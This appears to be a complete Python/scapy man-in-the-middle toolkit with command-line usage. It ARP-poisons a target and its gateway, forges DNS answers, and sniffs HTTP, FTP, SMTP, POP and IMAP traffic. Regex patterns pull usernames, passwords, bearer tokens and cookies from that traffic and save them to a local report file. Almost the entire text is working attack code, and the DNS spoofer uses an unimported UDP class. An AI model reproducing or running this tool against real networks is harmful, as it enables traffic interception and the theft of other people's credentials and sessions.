#!/usr/bin/env python3
"""
mitm.py — man-in-the-middle toolkit for Kali
ARP spoof (bidirectional) + credential sniffer + DNS spoof
Requires: scapy (pip3 install scapy), root, kernel ip_forward on
Usage:
  python3 mitm.py spoof -t 192.168.1.42 -g 192.168.1.1
  python3 mitm.py sniff -i wlan0 --time 120
  python3 mitm.py full -t 192.168.1.42 -g 192.168.1.1 -i eth0 --dns 192.168.1.37
"""

import argparse
import os
import re
import signal
import sys
import threading
import time

try:
    from scapy.all import (ARP, Ether, ICMP, IP, DNS, DNSQR, DNSRR, sniff,
                           send, sendp, srp, conf, get_if_hwaddr)
    conf.verb = 0
    HAVE_SCAPY = True
except ImportError:
    HAVE_SCAPY = False

CREDS = []  # (time, src_ip, protocol, payload)
STOP = threading.Event()

# credential regexes — plaintext protocols leak these
PATTERNS = [
    (re.compile(rb"(?:user|usern|login)[\w\s]*?[:=]\s*([^\s&<>\"]{3,60})", re.I),
     "http/basic"),
    (re.compile(rb"(?:pass|passwd|password|pwd)[\w\s]*?[:=]\s*([^\s&<>\"]{3,60})", re.I),
     "http/basic"),
    (re.compile(rb"(?i)^USER\s+(\S+)", re.M), "ftp/smtp"),
    (re.compile(rb"(?i)^PASS\s+(\S+)", re.M), "ftp/smtp"),
    (re.compile(rb"(?i)^AUTH PLAIN ([A-Za-z0-9+/=]+)", re.M), "smtp-auth"),
    (re.compile(rb"(?i)^AUTH LOGIN.*?\r?\n([A-Za-z0-9+/=]{4,})", re.S), "smtp-auth"),
    (re.compile(rb"(?i)^LIST|^RETR", re.M), "ftp-activity"),
    (re.compile(rb"Bearer\s+([A-Za-z0-9\-_.]{20,})", re.I), "http-token"),
    (re.compile(rb"Cookie:\s*([^\r\n]{5,200})", re.I), "http-cookie"),
]


def enable_forward(on=True):
    val = "1" if on else "0"
    with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
        f.write(val)


def get_mac(ip, iface):
    """ARP resolve a single host."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=2, iface=iface, verbose=False)
    if ans:
        return ans[0][1][Ether].src
    return None


class ArpSpoofer:
    """Continuous gratuitous ARP poison both directions, restore on stop."""

    def __init__(self, iface, target, gateway):
        self.iface = iface
        self.target = target
        self.gateway = gateway
        self.my_mac = get_if_hwaddr(iface)
        self.target_mac = get_mac(target, iface)
        self.gateway_mac = get_mac(gateway, iface)
        if not self.target_mac or not self.gateway_mac:
            raise SystemExit("[!] could not resolve MAC for target or gateway")
        print(f"[*] target  {target} -> {self.target_mac}")
        print(f"[*] gateway {gateway} -> {self.gateway_mac}")
        print(f"[*] me      {self.my_mac}")

    def _poison(self):
        # tell target: gateway is at me / tell gateway: target is at me
        send(Ether(src=self.my_mac, dst=self.target_mac) /
             ARP(op=2, pdst=self.target, psrc=self.gateway,
                 hwdst=self.target_mac, hwsrc=self.my_mac), verbose=False)
        send(Ether(src=self.my_mac, dst=self.gateway_mac) /
             ARP(op=2, pdst=self.gateway, psrc=self.target,
                 hwdst=self.gateway_mac, hwsrc=self.my_mac), verbose=False)

    def _restore(self):
        # hammer correct mappings 5x so target/gateway relearn
        for _ in range(5):
            send(Ether(src=self.gateway_mac, dst=self.target_mac) /
                 ARP(op=2, pdst=self.gateway, psrc=self.gateway,
                     hwdst="ff:ff:ff:ff:ff:ff", hwsrc=self.gateway_mac),
                 verbose=False)
            send(Ether(src=self.target_mac, dst=self.gateway_mac) /
                 ARP(op=2, pdst=self.target, psrc=self.target,
                     hwdst="ff:ff:ff:ff:ff:ff", hwsrc=self.target_mac),
                 verbose=False)
            time.sleep(0.3)

    def run(self):
        print("[*] poisoning (2s cycle). ctrl-c to restore.")
        try:
            while not STOP.is_set():
                self._poison()
                time.sleep(2)
        finally:
            print("\n[*] restoring ARP tables ...")
            self._restore()
            print("[+] restored")


class DnsSpoofer:
    """Reply to DNS queries from the target with our own answer."""

    def __init__(self, iface, domains, spoof_ip):
        self.iface = iface
        self.domains = domains  # dict: hostname -> ip, or {"*": ip} catch-all
        self.spoof_ip = spoof_ip

    def start(self):
        def filter_dns(pkt):
            if not pkt.haslayer(DNSQR):
                return False
            qname = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
            if "*" in self.domains:
                return True
            return any(qname == d or qname.endswith("." + d)
                       for d in self.domains)

        def cb(pkt):
            qname = pkt[DNSQR].qname
            reply = (IP(dst=pkt[IP].src, src=pkt[IP].dst) /
                     UDP(dport=pkt[UDP].sport, sport=53) /
                     DNS(id=pkt[DNS].id, qr=1, aa=1, qdcount=1, ancount=1,
                         qd=pkt[DNS].qd,
                         an=DNSRR(rrname=qname, ttl=300,
                                  rdata=self.spoof_ip)))
            send(reply, verbose=False)
            print(f"[dns] {pkt[IP].src} -> "
                  f"{qname.decode(errors='replace').rstrip('.')} "
                  f"poisoned to {self.spoof_ip}")

        sniff(filter="udp port 53", lfilter=filter_dns, prn=cb,
              iface=self.iface, store=False, stop_filter=lambda _: STOP.is_set())


def process_packet(pkt):
    """Extract credentials/interesting traffic from sniffed packets."""
    if not pkt.haslayer("TCP"):
        return
    raw = bytes(pkt["TCP"].payload)
    if not raw or len(raw) > 4096:
        return
    src = pkt["IP"].src if pkt.haslayer("IP") else "?"
    dst = pkt["IP"].dst if pkt.haslayer("IP") else "?"
    sport = pkt["TCP"].sport
    dport = pkt["TCP"].dport

    for rx, proto in PATTERNS:
        for m in rx.finditer(raw):
            val = m.group(1).decode(errors="replace").strip()
            if val and val not in ("password", "Password", "PASSWORD"):
                entry = (time.strftime("%H:%M:%S"), src, dst,
                         proto, val[:80])
                CREDS.append(entry)
                print(f"\n[{entry[0]}] {entry[1]} -> {entry[2]} "
                      f"{entry[3]}: {entry[4]}")

    # http request lines are gold — urls and host headers
    if raw.startswith(b"GET ") or raw.startswith(b"POST "):
        first = raw.split(b"\r\n")[0].decode(errors="replace")[:120]
        host = re.search(rb"Host:\s*([^\r\n]+)", raw)
        h = host.group(1).decode(errors="replace") if host else "?"
        print(f"[http] {src} -> {h} {first}")


def start_sniff(iface, time_s=None):
    """Sniff loop with credential extraction."""
    print("[*] sniffing for credentials ...")
    kwargs = dict(prn=process_packet, iface=iface, store=False,
                  stop_filter=lambda _: STOP.is_set())
    if time_s:
        threading.Timer(time_s, STOP.set).start()
    sniff(filter="tcp port 80 or tcp port 21 or tcp port 25 or tcp port 110 "
                 "or tcp port 143 or tcp port 8080", **kwargs)


def write_report(path):
    """Dump creds captured this session."""
    if not CREDS or not path:
        return
    with open(path, "w") as f:
        for t, src, dst, proto, val in CREDS:
            f.write(f"{t}\t{src} -> {dst}\t{proto}\t{val}\n")
    print(f"[*] report -> {path} ({len(CREDS)} entries)")


def main():
    ap = argparse.ArgumentParser(description="MITM toolkit")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("spoof")
    p.add_argument("-t", "--target", required=True)
    p.add_argument("-g", "--gateway", required=True)
    p.add_argument("-i", "--iface", default=None)

    p = sub.add_parser("sniff")
    p.add_argument("-i", "--iface", required=True)
    p.add_argument("--time", type=int, default=None)
    p.add_argument("--report", default="creds.txt")

    p = sub.add_parser("full")
    p.add_argument("-t", "--target", required=True)
    p.add_argument("-g", "--gateway", required=True)
    p.add_argument("-i", "--iface", required=True)
    p.add_argument("--dns", default=None, help="spoof dns to this ip (us)")
    p.add_argument("--report", default="creds.txt")

    args = ap.parse_args()
    if not HAVE_SCAPY:
        print("[!] scapy missing: pip3 install scapy", file=sys.stderr)
        sys.exit(1)
    if os.geteuid() != 0:
        print("[!] run as root (sudo)", file=sys.stderr)
        sys.exit(1)

    def handle_sig(sig, frm):
        STOP.set()
    signal.signal(signal.SIGINT, handle_sig)

    if args.cmd == "spoof":
        enable_forward(True)
        sp = ArpSpoofer(args.iface, args.target, args.gateway)
        sp.run()

    elif args.cmd == "sniff":
        start_sniff(args.iface, args.time)
        write_report(args.report)

    elif args.cmd == "full":
        enable_forward(True)
        print("[*] full mitm: arp poison + sniff"
              + (f" + dns spoof -> {args.dns}" if args.dns else ""))
        sp = ArpSpoofer(args.iface, args.target, args.gateway)
        poisoner = threading.Thread(target=sp.run, daemon=True)
        poisoner.start()
        time.sleep(1)
        if args.dns:
            ds = DnsSpoofer(args.iface, {"*": args.dns}, args.dns)
            dns_t = threading.Thread(target=ds.start, daemon=True)
            dns_t.start()
        start_sniff(args.iface, None)
        write_report(args.report)


if __name__ == "__main__":
    main()
